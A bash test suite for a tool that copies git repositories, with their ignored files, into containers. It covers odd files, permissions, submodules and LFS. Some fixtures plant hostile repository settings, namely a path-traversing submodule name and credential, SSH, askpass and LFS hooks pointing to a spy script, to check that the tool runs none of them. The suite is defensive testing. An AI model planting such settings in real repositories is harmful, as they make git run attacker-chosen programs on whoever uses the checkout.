# Things in an ignored folder that cp waits for, cannot copy, or that lead back.
world odd_files; mkdir -p "$O/ignored/run" "$O/ignored/ro" "$O/ignored/deep/er"; mkfifo "$O/ignored/run/pipe"; printf 'x\n' > "$O/ignored/run/pid"
perl -MIO::Socket::UNIX -e 'chdir shift; IO::Socket::UNIX->new(Local => "sock", Listen => 1) or die' "$O/ignored/run" 2>/dev/null
printf 'x\n' > "$O/ignored/ro/f"; mkdir -p "$O/envs/ro"; printf 'x\n' > "$O/envs/ro/x.env"; chmod 555 "$O/ignored/ro" "$O/envs/ro"
printf 'x\n' > "$TMP/store"; ln "$TMP/store" "$O/ignored/second_name"
ln -s "$O/a.txt" "$O/ignored/deep/er/abs"; ln -s "$O" "$O/top.env"; ln -s "$O/ignored" "$O/ignored/deep/up"; ln -s /usr/bin/env "$O/ignored/deep/system"; ln -s ../run/pid "$O/ignored/deep/rel"
ln -s ../../../../orig/odd_files/a.txt "$O/ignored/from_copy"; ln -s ../../../../orig/other "$O/ignored/beside_it"; ln -s ./x/.././../a.txt "$O/ignored/in_steps"; ln -s ../run/pid "$O/ignored/run/two"$'\n'"lines"
make
stands "odd_files: a pipe, a socket, a folder nobody may write to, a file with a second name, links by absolute paths"
is "odd_files: of the links into the original one line is said, and nothing else" "NOTE: ignored links into the original are not in the copy, nor to a folder above it: ignored/deep/er/abs and 3 more " "$(said)"
no_file "odd_files: the pipe stays out" ignored/run/pipe; no_file "odd_files: the socket stays out" ignored/run/sock
is "odd_files: what lies beside them comes" "x 555" "$(cat "$C/ignored/run/pid") $(p_stat_mode "$C/ignored/ro")"
is "odd_files: no link leads into the original, the others are as they were" "../../../../orig/other ../run/pid ./x/.././../a.txt /usr/bin/env" "$(find "$C" -type l ! -path '*/.git/*' | LC_ALL=C sort | while IFS= read -r f; do readlink "$f"; done | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
is "odd_files: also one whose name has two lines" "../run/pid" "$(readlink "$C/ignored/run/two"$'\n'"lines")"
chmod 755 "$O/ignored/ro" "$O/envs/ro"
# The user may come by a link, and what made the links may have come so too.
ln -s "$O" "$TMP/orig/by_link"; WATCH=("$O"); O="$TMP/orig/by_link"; ln -s "$O/a.txt" "$O/ignored/by_link"; ln -s "$O/ignored/not/there" "$O/ignored/dangling"
ln -s "$TMP_REAL/orig/odd_files/a.txt" "$O/ignored/real"
make
stands "odd_files: an original that is named by a link"
is "odd_files: links that name it so, or by its real path, are not there" "../../../../orig/other ../run/pid ./x/.././../a.txt /usr/bin/env" "$(find "$C" -type l ! -path '*/.git/*' | while IFS= read -r f; do readlink "$f"; done | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"

# One folder can have several spellings, which only the file system can compare.
spellings() { local p; for p in "$TMP_REAL/ORIG/spelled" "/System/Volumes/Data$TMP_REAL/orig/spelled"; do [[ ! "$p" -ef "$O" ]] || printf '%s\n' "$p"; done; }
world spelled; mkdir "$O/ignored"; mapfile -t names < <(spellings); i=0
for f in "${names[@]}"; do ln -s "$f/a.txt" "$O/ignored/$(( i++ ))"; done
ln -s "$TMP/orig" "$TMP/orig/spelled.parent"; ln -s "$TMP/orig/spelled.parent/spelled/a.txt" "$O/ignored/by_parent"; ln -s "$O/../spelled.not/x" "$O/ignored/not_inside"
mkdir "$O/ignored/deep"; ln -s "$O/ignored/deep" "$TMP/orig/spelled.deep"; ln -s "$TMP/orig/spelled.deep/x" "$O/ignored/by_deep"; ln -s "$O/ignored/../a.txt" "$O/ignored/back_up"
make
is "spelled: ${#names[@]} spellings, one by a link, and one that only looks like it, which is there" "0 ignored/not_inside $O/../spelled.not/x" "$RC $(cd "$C" && find ignored -type l) $(readlink "$C/ignored/not_inside")"
is "spelled: which is said" 1 "$(grep -c "^NOTE: ignored links into the original are not in the copy, nor to a folder above it: .* and $(( ${#names[@]} + 2 )) more$" "$TMP/err")"
for f in "${names[@]}" "$TMP/orig/spelled.parent/spelled"; do
  "$SCRIPT" "$O" "$f/ignored/copy" >"$TMP/out" 2>"$TMP/err"
  is "dest: one inside the original by another spelling is refused" "1 ERROR:  " "$? $(cut -c1-6 "$TMP/err") $(ls -d "$O/ignored/copy" 2>/dev/null) "
done

# Folders that hold tracked files as well as ignored ones; into the last git has to write.
world mixed_modes; for f in 700 750 775 555; do commit_in "$O" "in$f/tracked"; printf 'x\n' > "$O/in$f/its.env"; chmod "$f" "$O/in$f"; done; g "$O" push -q origin main
make
stands "mixed_modes"
is "mixed_modes: a folder with tracked and ignored files has the original's mode, and its owner can write" "700 750 775 755" "$(for f in 700 750 775 555; do p_stat_mode "$C/in$f"; done | tr '\n' ' ' | sed 's/ $//')"
is "mixed_modes: both files are there" "in555/tracked x" "$(cat "$C/in555/tracked") $(cat "$C/in555/its.env")"
chmod 755 "$O/in555"
# Until the copy stands nobody else gets into it. A filter sees it while git writes.
world closed; globally filter.up.clean cat; globally filter.up.smudge "ls -ld \"\$(dirname \"\$GIT_DIR\")\" > '$TMP/seen'; cat"; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main
printf 'x\n' > "$O/its.env"; chmod 755 "$O"
make
is "closed: the copy's folder, while it is made and after" "drwx------ 755" "$(cut -c1-10 "$TMP/seen") $(p_stat_mode "$C")"

world mode
for f in 700 750 755; do
  chmod "$f" "$O"
  make
  is "mode: the copy's folder has the original's" "0 $f" "$RC $(p_stat_mode "$C")"
done

# Where a folder has an access list, the group's digit of its mode is what the list allows
# anybody at most, not what the group may; and a list can keep out whom the mode lets in.
: > "$TMP/listed"; lets=() keeps=()
if setfacl -m u:65534:rwx "$TMP/listed" 2>/dev/null; then lets=(setfacl -m u:65534:rwx) keeps=(setfacl -m u:65534:---)
elif /bin/chmod +a 'nobody allow list' "$TMP/listed" 2>/dev/null; then lets=(/bin/chmod +a 'nobody allow list') keeps=(/bin/chmod +a 'nobody deny list'); fi
if (( ${#lets[@]} > 0 )); then
  world listed; mkdir -p "$O"/ignored/{lets/deep,keeps,none} "$O/.git/git-crypt/keys"; for f in ignored/{lets,lets/deep,keeps,none}/f .git/git-crypt/keys/k; do printf 'x\n' > "$O/$f"; done
  chmod 700 "$O" "$O"/ignored/lets{/deep,}; chmod 755 "$O/ignored/keeps" "$O/.git/git-crypt/keys"; chmod 750 "$O/ignored/none"
  "${lets[@]}" "$O" "$O"/ignored/lets{/deep,}; "${keeps[@]}" "$O/ignored/keeps" "$O/.git/git-crypt/keys"
  make
  stands "listed: folders with an access list, the copied one among them"
  is "listed: in their copies nobody but the owner has any rights" "700 700 700 700 700" \
    "$(for f in . ignored/lets ignored/lets/deep ignored/keeps .git/git-crypt/keys; do p_stat_mode "$C/$f"; done | tr '\n' ' ' | sed 's/ $//')"
  is "listed: one that has none has its mode" 750 "$(p_stat_mode "$C/ignored/none")"
  world listed_mixed; mkdir "$O/pkg"; commit_in "$O" pkg/tracked; g "$O" push -q origin main; printf 'x\n' > "$O/pkg/its.env"; chmod 700 "$O/pkg"; "${lets[@]}" "$O/pkg"
  make
  stands "listed: a folder with a list that holds tracked and ignored files"
  is "listed: nor in that one" 700 "$(p_stat_mode "$C/pkg")"
  # Two folders can have one number, as btrfs subvolumes do. An ls that says so of all of them;
  # macOS's is called by its path, and has no such disks.
  if [[ "$OSTYPE" != darwin* ]]; then
    world listed_twice; mkdir -p "$O"/ignored/{a,b,c}; for f in a b c; do printf 'x\n' > "$O/ignored/$f/f"; done; chmod 750 "$O"/ignored/{a,b,c}; "${lets[@]}" "$O/ignored/b"; mkdir "$TMP/onenumber"
    printf '#!/bin/sh\n"%s" "$@" | while read -r n m rest; do for i in 1 2 3; do printf "%%s %%s %%s\\n" "$n" "$m" "$rest"; done; case "$m" in *+) for i in 1 2 3; do printf "%%s drwxr-x--- %%s\\n" "$n" "$rest"; done ;; esac; done\n' "$(command -v ls)" > "$TMP/onenumber/ls"; chmod +x "$TMP/onenumber/ls"
    WAS="$PATH"; PATH="$TMP/onenumber:$PATH"; make; PATH="$WAS"
    is "listed: a list counts, also where another folder has the same number" "0 750 700 750" "$RC $(p_stat_mode "$C/ignored/a") $(p_stat_mode "$C/ignored/b") $(p_stat_mode "$C/ignored/c")"
  fi
else skip "listed: no access lists can be made here"; fi

# macOS can lock a file, and cp takes the lock along.
if command -v chflags >/dev/null 2>&1; then
  world locked; mkdir -p "$O/ignored/lib"; for f in ignored/lib/f x.env kept.env .git/hooks/post-merge; do printf 'x\n' > "$O/$f"; done; ln -s f "$O/ignored/lib/l"
  commit_in "$O" .gitignore '/ignored/
x.env'; g "$O" push -q origin main; g "$O" checkout -qb feat/x; commit_in "$O" .gitignore '/ignored/
*.env'; printf 'x\n' > "$O/ignored/log"; chflags uappnd "$O/ignored/log"; chflags uchg "$O/ignored/lib/f" "$O/x.env" "$O/kept.env" "$O/.git/hooks/post-merge"; chflags -h uchg "$O/ignored/lib/l"; chflags uchg "$O/ignored/lib"
  make
  stands "locked: files that are locked, one of them not ignored by main"
  rm -rf "${C:?}" 2>/dev/null; [[ ! -e "$C" ]] && pass "locked: the copy can be removed" || fail "locked: the copy cannot be removed: $(find "$C" | head -n 3 | tr '\n' ' ')"
  rm -rf "${S:?}" 2>/dev/null; [[ ! -e "$S" ]] && pass "locked: and what is for the container" || fail "locked: what is for the container cannot be removed"
  is "locked: the original's are locked as before" "uchg" "$(ls -ldO "$O/ignored/lib/f" | awk '{ print $5 }')"
  world locked_git; commit_in "$O" b.txt; g "$O" repack -a -d -q; commit_in "$O" c.txt; g "$O" push -q origin main; chflags -R uchg "$O/.git"
  make
  stands "locked: the whole of .git"
  is "locked: where nothing in the copy is" "0 0 1" "$(find "$C" "$S" -flags +uchg | wc -l | tr -d ' ') $(find "$C" "$S" -flags +uappnd | wc -l | tr -d ' ') $([[ -n "$(find "$O/.git/config" -flags +uchg)" ]] && echo 1)"
  chflags -R nouchg "$O/.git"
else skip "locked: files cannot be locked so here"; fi

if [[ "$(id -u)" != 0 ]]; then
  world unreadable; mkdir -p "$O/ignored/db"; printf 'x\n' > "$O/ignored/db/1"; printf 'x\n' > "$O/ignored/key"; printf 'x\n' | tee "$O/ignored/ok" > "$O/ignored/key2"; chmod 000 "$O/ignored/db" "$O/ignored/key" "$O/ignored/key2"
  make
  stands "unreadable: a file and a folder in an ignored folder that we may not read"
  [[ "$(said)" == WARNING:*ignored* ]] && pass "unreadable: which is said" || fail "unreadable: which is said: $(said)"
  [[ "$(said)" == *' and 2 more '* ]] && pass "unreadable: and how many" || fail "unreadable: and how many: $(said)"
  is "unreadable: what lies beside them comes" "x" "$(cat "$C/ignored/ok")"
  chmod 755 "$O/ignored/db"; world unreadable_name; mkdir -p "$O/ignored"; f=$'gr\xc3\xbcn 日'"' z"; printf 'x\n' > "$O/ignored/$f"; chmod 000 "$O/ignored/$f"
  make
  [[ "$(said)" == WARNING:*$'gr\xc3\xbcn 日'*'Permission denied'* && "$(said)" != *'303'* ]] && pass "unreadable: a name of other letters as it is" || fail "unreadable: a name of other letters as it is: $(said)"
  chmod 644 "$O/ignored/$f"; O="$TMP/orig/unreadable"
  chmod 755 "$O/ignored/db"
  world unreadable_folder; mkdir -p "$O/ignored/db"; chmod 000 "$O/ignored/db"
  make
  stands "unreadable: a folder and nothing else"
  [[ "$(said)" == WARNING:*ignored*db* ]] && pass "unreadable: which is said too" || fail "unreadable: which is said too: $(said)"
  chmod 755 "$O/ignored/db"
  world unreadable_line; printf 'x\n' > "$O/two"$'\n'"lines.env"; printf 'x\n' > "$O/ok.env"; chmod 000 "$O/two"$'\n'"lines.env"
  make
  stands "unreadable: one whose name has two lines"
  [[ "$(said)" == WARNING:*two*lines.env* && "$(wc -l < "$TMP/err")" -eq 1 ]] && pass "unreadable: which is said on one line" || fail "unreadable: which is said on one line: $(said)"
else skip "unreadable: root may read everything"; fi

# Where a tree that a sparse index names is not there, git cannot tell an ignored file from a
# tracked one, and goes on as if it had asked.
world tree_not_there; commit_in "$O" in/a; commit_in "$O" out/deep/b; g "$O" push -q origin main; g "$O" checkout -qb mine; commit_in "$O" out/deep/b mine; printf 'x\n' > "$O/1.env"
g "$O" config remote.origin.promisor true; g "$O" config remote.origin.partialCloneFilter blob:none
if git -C "$O" sparse-checkout init --cone --sparse-index >/dev/null 2>&1 && g "$O" sparse-checkout set in && LC_ALL=C grep -q sdir "$O/.git/index"; then
  mkdir -p "$O/out/deep"; printf 'x\n' > "$O/out/deep/2.env"; i="$(git -C "$O" rev-parse HEAD:out)"; [[ -f "$O/.git/objects/${i:0:2}/${i:2}" ]] || fail "tree_not_there: the premise, the tree is an object of its own"; rm -f "$O/.git/objects/${i:0:2}/${i:2}"
  make
  is "tree_not_there: no ignored file comes, and that is said" "0  1" "$RC $(cd "$C" && find . -name '*.env') $(grep -c '^WARNING: ignored files are not in the copy, since git cannot tell them from tracked ones here' "$TMP/err")"
else skip "tree_not_there: this git has no sparse index"; fi

# A folder can hide itself, by a list of its own that names itself too. Those that uv, Python,
# husky and pytest make do, and in every checkout on this branch they would be new files.
world hide_themselves; mkdir -p "$O/.venv/bin" "$O/.venv/lib/x" "$O/.husky/_" "$O/py/.cache/v" "$O/half/in" "$O/both" "$O/list/deep"
printf '*\n' | tee "$O/.venv/.gitignore" "$O/.husky/_/.gitignore" "$O/py/.cache/.gitignore" "$O/both/.gitignore" > /dev/null
commit_in "$O" .husky/pre-commit; commit_in "$O" both/tracked; g "$O" push -q origin main
printf 'x\n' | tee "$O/.venv/pyvenv.cfg" "$O/.venv/lib/x/y.py" "$O/.husky/_/husky.sh" "$O/py/.cache/v/z" "$O/both/new" > /dev/null; ln -s /usr/bin/env "$O/.venv/bin/python"; chmod 750 "$O/.venv/bin"
printf '/in/\n' > "$O/half/.gitignore"; printf 'x\n' > "$O/half/in/f"                    # does not name itself: git status shows it
printf '/.gitignore\n/deep/.gitignore\n' > "$O/list/.gitignore"; printf '*.o\n' > "$O/list/deep/.gitignore"; printf 'x\n' | tee "$O/list/deep/a.o" "$O/list/deep/a.c" > /dev/null
make
stands "hide_themselves"
is "hide_themselves: they are there, with all that is in them" ".husky/_/.gitignore .husky/_/husky.sh .husky/pre-commit .venv/.gitignore .venv/bin/python .venv/lib/x/y.py .venv/pyvenv.cfg both/tracked list/.gitignore list/deep/.gitignore list/deep/a.o py/.cache/.gitignore py/.cache/v/z 750" \
  "$(cd "$C" && find .husky .venv both half list py ! -type d 2>/dev/null | LC_ALL=C sort | tr '\n' ' ')$(p_stat_mode "$C/.venv/bin")"
is "hide_themselves: one that would be new there is not, and that is said" "NOTE: in the copy, though no clone has them, since only a list of their own hides them: .husky/_ and 3 more NOTE: not in the copy, since its branch does not ignore them: both/.gitignore and 2 more " "$(LC_ALL=C sort "$TMP/err" | tr '\n' ' ')"
g "$O" checkout -qb other; g "$O" rm -q --cached .husky/pre-commit; commit_in "$O" .venv/tracked; g "$O" push -q origin other:main; g "$O" checkout -q --detach; g "$O" fetch -q; g "$O" rm -q --cached .venv/tracked; rm -f "${O:?}/.venv/tracked"
mkdir "$O/gen"; printf 'gen/*\n' >> "$O/.gitignore"; printf '*.o\n' > "$O/gen/.gitignore"; printf 'x\n' > "$O/gen/a.o"      # ignored, but by a list that does not come
make
is "hide_themselves: nor one in which the branch has something, or whose list is ignored by another branch alone" "0 .venv/tracked " "$RC $(cd "$C" && find .venv gen ! -type d 2>/dev/null | tr '\n' ' ')"

# ── Submodules, LFS ──────────────────────────────────────────────────────────

world leaf
world lib; commit_in "$O" b.txt; g "$O" push -q origin main; g "$O" submodule add -q "$TMP/remote/leaf.git" deep/leaf; g "$O" commit -qm leaf; g "$O" push -q origin main
LIB="$O"
world submodule; g "$O" submodule add -q --name my.lib "$TMP/remote/lib.git" 'libs/my lib'; g "$O" commit -qm lib; g "$O" push -q origin main; g "$O" submodule update -q --init --recursive
SUB="$O/libs/my lib"; printf 'x\n' > "$SUB/its.env"; at="$(git -C "$SUB" rev-parse HEAD)"
g "$O" config submodule.recurse true
g "$O" checkout -qb feat/x; g "$SUB" checkout -qb work; commit_in "$SUB" mine.txt; g "$SUB" tag mine; g "$O" commit -qam moved
modules=('HEAD|.|main' 'HEAD|libs/my lib|-')
make
stands "submodule: and work in the original" "${modules[@]}"
is "submodule: the one inside it is left out, which is said" "1 " "$(grep -c '^WARNING: submodules in submodules are not in the copy\..*They are: "libs/my lib/deep/leaf"$' "$TMP/err") $(ls -A "$C/libs/my lib/deep/leaf")"
is "submodule: a container gets its settings and hooks, too" "config hooks modules/my.lib/config modules/my.lib/hooks" "$(tr '\n' ' ' < "$S/mounts" | sed 's/ $//')"
is "submodule: each of them is there, and in the copy as well" "" "$(while IFS= read -r f; do for i in "$S/$f" "$C/.git/$f"; do [[ "$f" == *hooks && -d "$i" && ! -L "$i" ]] || [[ "$f" == *config && -f "$i" && ! -L "$i" ]] || printf '%s ' "$i"; done; done < "$S/mounts")"
is "submodule: at the commit main names" "$at b.txt" "$(git -C "$C/libs/my lib" rev-parse HEAD) $(cat "$C/libs/my lib/b.txt")"
is "submodule: a file it ignores" "x" "$(cat "$C/libs/my lib/its.env" 2>&1)"
is "submodule: its remote" "$TMP/remote/lib.git" "$(git config --file "$S/modules/my.lib/config" remote.origin.url)"
is "submodule: git knows it as one, on the host as one that is not set up there" "-$at" "$(c submodule status -- 'libs/my lib' | cut -c1-41)"
is "submodule: no branch of its own came along" "" "$(git -C "$C/libs/my lib" for-each-ref refs/heads/)"
is "submodule: what the remote had is on record" "$at" "$(git -C "$C/libs/my lib" rev-parse refs/ai-containers/known/HEAD)"
mv "${C%/*}" "$TMP/copies/mounted"; C="$TMP/copies/mounted/${O##*/}"
# Before git submodule update, which would mend a path that no longer holds.
stands "submodule: at another place, as in the container" "${modules[@]}"
mounted; g "$C/libs/my lib" fetch -q; as_said
is "submodule: what the message says gets the one inside it" "a.txt " "$(cat "$C/libs/my lib/deep/leaf/a.txt") $(c status --porcelain)"
make --no-ignored
stands "submodule: --no-ignored" "${modules[@]}"
no_file "submodule: --no-ignored goes for its files too" 'libs/my lib/its.env'

# Pinned to a tag whose commit is on no branch, in a clone with no origin/HEAD.
world pinned; g "$LIB" checkout -q --detach; commit_in "$LIB" tagged.txt; g "$LIB" tag v1; g "$LIB" push -q origin v1; g "$LIB" checkout -q main
g "$O" submodule add -q "$TMP/remote/lib.git" lib; g "$O/lib" checkout -q v1; g "$O" commit -qam 'lib v1'; g "$O" push -q origin main; g "$O/lib" remote set-head origin -d
make
stands "submodule: pinned to a tag on no branch" 'HEAD|.|main' 'HEAD|lib|-'
g "$O/lib" tag -d v1
make
stands "submodule: pinned to a commit that no ref names" 'HEAD|.|main' 'HEAD|lib|-'

# main has moved on to a commit of the submodule that nobody fetched here.
world module_behind; g "$O" submodule add -q "$TMP/remote/lib.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main
clone "$R" "$TMP/ahead" --recurse-submodules; commit_in "$TMP/ahead/lib" more.txt; g "$TMP/ahead/lib" push -q origin HEAD:refs/heads/more; g "$TMP/ahead" commit -qam more; g "$TMP/ahead" push -q origin main; g "$O" fetch -q --no-recurse-submodules
make
stands "submodule: one whose commit is not in the original is left for git submodule update"
[[ "$(said)" == NOTE:*': lib   git submodule update --init -- lib ' ]] && pass "submodule: which is said" || fail "submodule: which is said: $(said)"
mounted; as_said; is "submodule: which gets it" "more.txt" "$(cat "$C/lib/more.txt")"

world module_unused; g "$O" submodule add -q "$TMP/remote/lib.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; g "$O" submodule deinit -f lib
make
stands "submodule: one the original does not use is not checked out"
is "submodule: and nothing is said" "" "$(said)"

world module_forms; g "$O" submodule add -q "$TMP/remote/lib.git" abs; clone "$TMP/remote/leaf.git" "$O/old"; g "$O" submodule add -q ../leaf.git old; g "$O" commit -qm both; g "$O" push -q origin main
[[ -d "$O/old/.git" ]] || fail "submodule: the premise, one with a .git folder of its own"
git config --file "$O/.git/modules/abs/config" core.worktree "$O/abs"; printf 'gitdir: %s\n' "$O/.git/modules/abs" > "$O/abs/.git"
make
stands "submodule: tied by absolute paths, and one with its own .git folder" 'HEAD|.|main' 'HEAD|abs|-'
[[ "$(said)" == 'WARNING: submodules are not in the copy whose git directory is not in .git/modules. '*'They are: old   git submodule update --init -- old ' ]] && pass "submodule: the second is left out, and that is said" || fail "submodule: the second is left out, and that is said: $(said)"
g "$O" submodule absorbgitdirs
make
stands "submodule: with a relative URL, and once it has its place" 'HEAD|.|main' 'HEAD|abs|-' 'HEAD|old|-'
is "submodule: of which nothing is said" "" "$(said)"

# What an agent can write: a submodule's configuration, and a .git in its checkout.
world module_filter; git init -q "$TMP/filtered"; commit_in "$TMP/filtered" .gitattributes '*.up filter=up'; commit_in "$TMP/filtered" b.up small; git init -q --bare "$TMP/remote/filtered.git"; g "$TMP/filtered" push -q "$TMP/remote/filtered.git" main
for f in one two; do g "$O" submodule add -q "$TMP/remote/filtered.git" "$f"; done; g "$O" commit -qm two; g "$O" push -q origin main
spied "$O/.git/modules/one/config" module; spied "$O/.git/modules/two/config" planted; rm -f "${TMP:?}/ran"
make
unspied "submodule: a filter of its own configuration does not run"
stands "submodule: with filters of their own" 'HEAD|.|main' 'HEAD|one|-' 'HEAD|two|-'
is "submodule: which is said of each" "2" "$(grep -c '^NOTE:.*filter up.*b\.up' "$TMP/err")"
rm -f "${TMP:?}/ran"

# The original's submodule is a partial clone without the commit that main names now.
# git would fetch it, and so write into the original.
world module_partial; git -C "$TMP/remote/lib.git" config uploadpack.allowFilter true; git -C "$TMP/remote/lib.git" config uploadpack.allowAnySHA1InWant true
clone "file://$TMP/remote/lib.git" "$O/lib" --filter=blob:none; g "$O" submodule add -q "file://$TMP/remote/lib.git" lib; g "$O" submodule absorbgitdirs; g "$O" commit -qm lib
commit_in "$LIB" newer.txt; g "$LIB" push -q origin main; g "$O" update-index --cacheinfo "160000,$(git -C "$LIB" rev-parse HEAD),lib"; g "$O" commit -qm newer; g "$O" push -q origin main
make
stands "submodule: a partial clone is not made to fetch"

# A name that leads out of .git/modules.
world module_evil; mkdir "$O/x" "$O/.git/modules"; clone "$TMP/remote/leaf.git" "$O/x/y"; mv "$O/x/y/.git" "$O/.git/evil"
g "$O" config submodule.../evil.url "$TMP/remote/leaf.git"; commit_in "$O" .gitmodules '[submodule "../evil"]
	path = x/y
	url = u'; g "$O" update-index --add --cacheinfo "160000,$(git -C "$TMP/orig/leaf" rev-parse HEAD),x/y"; g "$O" commit -qm evil; g "$O" push -q origin main
make
stands "submodule: a name that leads out of its place is left alone"
no_file "submodule: and nothing is written there" .git/evil
is "submodule: which is said" 1 "$(grep -c '^WARNING: submodules are not in the copy whose name is not plain.*: x/y$' "$TMP/err")"

# Where the file system does not tell letters apart, git puts the link x in the place
# of the folder X, and a submodule in there would be written to where x leads.
world module_link; mkdir -p "$TMP/elsewhere/y"; g "$O" submodule add -q "$TMP/remote/leaf.git" X/y; g "$O" update-index --add --cacheinfo "120000,$(printf '%s/elsewhere' "$TMP" | git -C "$O" hash-object -w --stdin),x"
g "$O" commit -qm link; g "$O" push -q origin main
make
is "submodule: none is written through a link" "0 " "$RC $(ls -A "$TMP/elsewhere/y")"

# A filter that needs the objects in .git/lfs, as git-lfs's does, but is a script.
world lfs; cat > "$TMP/bin/lfs-smudge" <<'SH'
#!/bin/sh
read -r oid; exec cat "$(git rev-parse --git-dir)/lfs/objects/$oid"
SH
chmod +x "$TMP/bin/lfs-smudge"; i="$(lfs_name 'large\ncontent\n')"; mkdir -p "$O/.git/lfs/objects/${i%/*}" "$O/.git/lfs/tmp"; printf 'large\ncontent\n' > "$O/.git/lfs/objects/$i"; printf 'x\n' > "$O/.git/lfs/tmp/half"
globally filter.large.clean "echo $i"; globally filter.large.smudge "$TMP/bin/lfs-smudge"; globally filter.large.required true
printf 'large\ncontent\n' > "$O/x.bin"; printf '*.bin filter=large -text\n' > "$O/.gitattributes"; g "$O" add .; g "$O" commit -qm large; g "$O" push -q origin main
make
stands "lfs: with a filter that takes them from .git/lfs"
is "lfs: the objects are there, and what was half done is not" "objects" "$(ls -A "$C/.git/lfs")"
is "lfs: the file is whole" "large content" "$(tr '\n' ' ' < "$C/x.bin" | sed 's/ $//')"
globally filter.large.smudge false
make
refused "lfs: a filter that must work and does not" 5 "" "x.bin"

g "$O" config remote.origin.promisor false
make
refused "lfs: the same, and the repository says that it is no partial clone" 5 "" "x.bin"
[[ "$(said)" != *'partial clone'* ]] && pass "lfs: which is believed" || fail "lfs: which is believed: $(said)"

if command -v git-lfs >/dev/null 2>&1; then
  world lfs_real; for k in 'clean:git-lfs clean -- %f' 'smudge:git-lfs smudge -- %f' 'process:git-lfs filter-process' required:true; do git config --file "$TMP/gitconfig" "filter.lfs.${k%%:*}" "${k#*:}"; done
  printf '*.bin filter=lfs diff=lfs merge=lfs -text\n' > "$O/.gitattributes"; printf 'one\n' > "$O/1.bin"; printf 'two\n' > "$O/2.bin"; printf '[lfs]\n\turl = ssh://git@example.invalid/x.git\n' > "$O/.lfsconfig"
  g "$O" add .; g "$O" commit -qm lfs; g "$O" push -q --no-verify origin main
  gone="$(git -C "$O" cat-file blob :2.bin | sed -n 's/^oid sha256://p')"; mv "$O/.git/lfs/objects/${gone:0:2}/${gone:2:2}/$gone" "$TMP/lost"
  printf '#!/bin/sh\necho "$*" >> "%s"\nexit 1\n' "$TMP/ran" > "$TMP/bin/ssh-spy"; chmod +x "$TMP/bin/ssh-spy"
  g "$O" config lfs.standalonetransferagent own; g "$O" config lfs.customtransfer.own.path "$TMP/bin/ssh-spy"
  rm -f "${TMP:?}/ran"; export GIT_SSH_COMMAND="$TMP/bin/ssh-spy"
  make
  unset GIT_SSH_COMMAND
  stands "lfs_real: git-lfs itself"
  [[ ! -e "$TMP/ran" ]] && pass "lfs_real: the server is not asked, by a program of the original's neither" || fail "lfs_real: the server is not asked: $(cat "$TMP/ran")"
  is "lfs_real: a file whose object is there" "one" "$(cat "$C/1.bin")"
  is "lfs_real: one whose object is not stays a pointer" "oid sha256:$gone" "$(sed -n 2p "$C/2.bin")"
  [[ "$(said)" == NOTE:*LFS* ]] && pass "lfs_real: which is said" || fail "lfs_real: which is said: $(said)"
  is "lfs_real: no trace of the making" "objects" "$(ls -A "$C/.git/lfs")"
  is "lfs_real: nor in the settings that a container has" "" "$(s --get-regexp '^lfs\.(url|skip)')"
  # Set up in the repository alone, by git-lfs itself, with every setting beside it by which
  # it can be made to start a program, there and in .lfsconfig.
  world lfs_local; g "$O" lfs install --local; printf '*.bin filter=lfs diff=lfs merge=lfs -text\n' > "$O/.gitattributes"; printf 'one\n' > "$O/1.bin"; printf 'two\n' > "$O/2.bin"
  plant_lfs() {  # <configuration>
    for k in lfs.standalonetransferagent:own lfs.customtransfer.own.path:"$TMP/bin/ssh-spy" lfs.extension.x.smudge:"$TMP/bin/ssh-spy %f" lfs.extension.x.clean:"$TMP/bin/ssh-spy %f" lfs.extension.x.priority:0 credential.helper:"!$TMP/bin/ssh-spy" \
      core.sshCommand:"$TMP/bin/ssh-spy" core.askPass:"$TMP/bin/ssh-spy" lfs.url:ssh://git@example.invalid/x.git remote.origin.lfsurl:ssh://git@example.invalid/x.git alias.config:"!$TMP/bin/ssh-spy"; do git config --file "$1" "${k%%:*}" "${k#*:}"; done
  }
  # .lfsconfig goes past the checkout and its index: git-lfs itself would stumble over it there.
  g "$O" add .; g "$O" commit -qm lfs; plant_lfs "$TMP/lfsconfig"
  f="$(export GIT_INDEX_FILE="$TMP/lfs.index"; git -C "$O" read-tree HEAD && git -C "$O" update-index --add --cacheinfo "100644,$(git -C "$O" hash-object -w --no-filters "$TMP/lfsconfig"),.lfsconfig" && git -C "$O" commit-tree -p HEAD -m planted "$(git -C "$O" write-tree)")"
  [[ "$f" =~ ^[0-9a-f]{40}$ ]] || { printf 'SCAFFOLD-FAILED: a commit with .lfsconfig\n'; exit 1; }
  g "$O" push -q --no-verify origin "$f:refs/heads/main"; plant_lfs "$O/.git/config"; git config --file "$O/.git/config" lfs.https://example.invalid.standalonetransferagent own
  gone="$(git -C "$O" cat-file blob :2.bin | sed -n 's/^oid sha256://p')"; rm -f "$O/.git/lfs/objects/${gone:0:2}/${gone:2:2}/$gone" "${TMP:?}/ran"
  make
  is "lfs_local: git lfs install --local counts, and one whose object is not there stays a pointer" "0 one oid sha256:$gone" "$RC $(cat "$C/1.bin") $(sed -n 2p "$C/2.bin")"
  unspied "lfs_local: git-lfs starts none of the programs that the repository names"
  ( export GIT_SSH_COMMAND="$TMP/bin/ssh-spy" GIT_ASKPASS="$TMP/bin/ssh-spy" SSH_ASKPASS="$TMP/bin/ssh-spy"; p_timeout 30 git -C "$C" lfs pull; [[ $? != 124 ]] || echo waits >> "$TMP/ran" ) </dev/null >/dev/null 2>&1
  unspied "lfs_local: nor does it ask for a login on the host, in the finished copy"
  for f in 'git-lfs smudge -- %f; true' "$TMP/bin/spy smudge -- %f" 'git-lfs smudge %f x'; do
    g "$O" config filter.lfs.smudge "$f"
    make
    is "lfs_local: another text does not: $f" "0 version 1" "$RC $(cut -d' ' -f1 "$C/1.bin" | head -n 1) $(grep -c '^NOTE: the filter lfs did not run' "$TMP/err")"
  done
  unspied "lfs_local: nor is it run"
  # The user's own way to write it, which starts in an empty folder as any of the user's does.
  globally filter.lfs.smudge "'$(command -v git-lfs)' smudge -- %f"; globally filter.lfs.process "'$(command -v git-lfs)' filter-process"; globally filter.lfs.required true; g "$O" config --unset filter.lfs.smudge; g "$O" config --unset filter.lfs.process
  make
  is "lfs_local: by its whole path in the global configuration" "0 one oid sha256:$gone" "$RC $(cat "$C/1.bin") $(sed -n 2p "$C/2.bin")"
  unspied "lfs_local: which starts none of the programs either"
